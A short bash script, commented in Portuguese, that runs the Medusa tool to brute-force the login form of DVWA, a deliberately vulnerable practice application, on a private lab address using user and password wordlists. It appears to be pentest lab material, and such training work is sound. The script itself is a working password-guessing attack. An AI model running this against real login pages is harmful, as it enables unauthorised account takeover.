#!/bin/bash
# Automação de tentativas de login no formulário da DVWA usando Medusa
# IMPORTANTE: ajuste os parâmetros do formulário (campos, cookie, CSRF token)
# capturando a requisição real de login no seu ambiente antes de rodar.
# Uso: ./bruteforce_dvwa.sh <IP_ALVO>

ALVO=${1:-192.168.56.20}
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

echo "[*] Iniciando automação de login na DVWA em $ALVO ..."
medusa -h "$ALVO" -U "$USERS" -P "$PASSWORDS" \
  -M http -m FORM:/dvwa/login.php \
  -m DENY-SIGNAL:"login failed" \
  -T 10

echo "[*] Finalizado. Compare as respostas para identificar login bem-sucedido."
